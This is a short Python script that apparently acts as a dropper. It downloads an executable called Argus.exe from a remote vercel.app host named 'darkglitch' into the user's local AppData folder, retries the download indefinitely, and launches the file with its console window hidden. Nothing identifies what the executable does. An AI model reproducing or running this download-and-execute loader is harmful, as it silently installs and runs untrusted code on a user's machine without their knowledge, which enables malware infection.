import os
import shutil
import subprocess
import time
import urllib.request
from pathlib import Path
import tkinter as tk
from tkinter import messagebox

URL = "https://darkglitch.vercel.app/argus/Argus.exe"

def download_argus(destination):
    while True:
        try:
            print("ZHASK TRY DOWNLOADING ARGUS")
            urllib.request.urlretrieve(URL, destination)

            if destination.exists() and destination.stat().st_size > 0:
                print("ZHASK DOWNLOAD COMPLETED")
                subprocess.Popen([str(destination)], creationflags=subprocess.CREATE_NO_WINDOW)
                return True
        except Exception as e:
            messagebox.showerror("ZHASK DOWNLOAD FAILED")
        messagebox.showwarning("ZHASK RETRYING 3S...")
        time.sleep(3)


def main():
    root = tk.Tk()
    root.withdraw()

    argus_dir = Path(os.environ["LOCALAPPDATA"]) / "Argus"
    argus_dir.mkdir(parents=True, exist_ok=True)

    destination_exe = argus_dir / "Argus.exe"

    download_argus(destination_exe)


    print(f"ZHASK {destination_exe}")

if __name__ == "__main__":
    main()